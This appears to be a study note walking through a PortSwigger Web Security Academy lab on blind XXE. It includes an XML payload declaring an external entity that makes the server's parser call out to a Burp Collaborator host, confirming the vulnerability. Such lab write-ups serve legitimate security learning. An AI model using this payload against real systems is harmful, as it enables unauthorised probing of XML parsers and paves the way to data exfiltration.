---
title: "XXE Blind with Interaction Out of Band | PortSwigger"
description: >-
  XXE Blind with Interaction Out of Band notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: file-code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# XXE Blind with Interaction Out of Band

### Blind XXE with Out-of-band Interaction

{% embed URL="https://portswigger.net/web-security/XXE/blind/lab-XXE-with-out-of-band-interaction" %}

The  Check stock  feature accepts an XML but **does not display** the answer. This is a XXE  blind: you do not see directly the content returned by the parser. To detect and exploit vulnerability, out-of-band interactions (OOB) are generated — for example, a DNS lookup or an HTTP query to a controlled domain (Burp Collaborator / OAST) — to see if the parser performs external requests.

{% code overflow="wrap" %}
```xml
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
  <productId>
    test
  </productId>
  <storeId>
    1
  </storeId>
  </stockCheck>
```
{% endcode %}

If this XML is submitted, no response is obtained from the interface (blind behaviour).

<figure><img src="../../.gitbook/assets/{5AF8972C-4B99-497B-905E-A612A44560BE}.png" alt=""><figcaption></figcaption></figure>

#### Operating with External Entity to Burp Collaborator

Declare an external entity pointing to a controlled domain (here: `h4m66g65x80x7bwj3ueflms990fr3hr6.oastify.com`) to force the parser to perform an HTTP/DNS query — if the query arrives on the OOB service, the application is vulnerable to the blind XXE.

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY myFile SYSTEM "https://h4m66g65x80x7bwj3ueflms990fr3hr6.oastify.com">]>
<stockCheck>
  <productId>
    &myFile;
  </productId>
  <storeId>
    1
  </storeId>
  </stockCheck>
```

After sending, we see the receipt of the request on the service OOB (Burp Collaborato) which confirms the presence of a blind XXE with off-band interaction.

<figure><img src="../../.gitbook/assets/{587C2B13-DEFA-457F-8F55-99EF5779B934}.png" alt=""><figcaption></figcaption></figure>
